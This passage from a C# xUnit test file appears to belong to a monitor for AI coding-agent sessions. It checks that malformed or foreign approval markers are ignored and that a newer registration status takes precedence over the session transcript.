        await using var source = f.Source();

        await source.RefreshAsync();
        Assert.Equal(("node-3", (bool?)true), (CodexApprovalId.Parse(source.Get(Id)!.Question!.Id)?.DecisionId, source.Get(Id)!.Question!.AnswerAtMachine));

        // Its own sender refuses these as unreadable, so they are no approval to answer.
        foreach (var marker in new Action[]
        {
            () => f.CodexApprovalMarker(Id, "node-4", attempted: false),
            () => f.CodexApprovalMarker(Id, "node-5", attempted: "yes"),
            () => f.CodexApprovalMarker(Id, "node-6", owner: "someone-else"),
            () => File.WriteAllText(Path.Combine(f.CodexRegistrations, Id + ".approval.json"), "{\"SessionId\":"),
        })
        {
            marker();
            await source.RefreshAsync();
            Assert.Null(source.Get(Id)!.Question);
        }
    }

    [Fact]
    public async Task A_registration_status_newer_than_the_rollout_is_used()
    {
        using var f = new Fixture();
        var rollout = f.CodexTranscript(Id);
        f.CodexRegistration(Id, 950, rollout, status: "idle", updated: Fixture.T0.AddSeconds(20));
        f.Processes.Run(AgentKind.Codex, 950);
        Fixture.Append(rollout, Codex.Event(new { type = "task_started" }, 1));
        await using var source = f.Source();

        await source.RefreshAsync();

        var s = source.Get(Id)!;
        Assert.Equal(SessionStatus.Idle, s.Status);
        Assert.Equal("gpt-fixture", s.Model);
    }
}
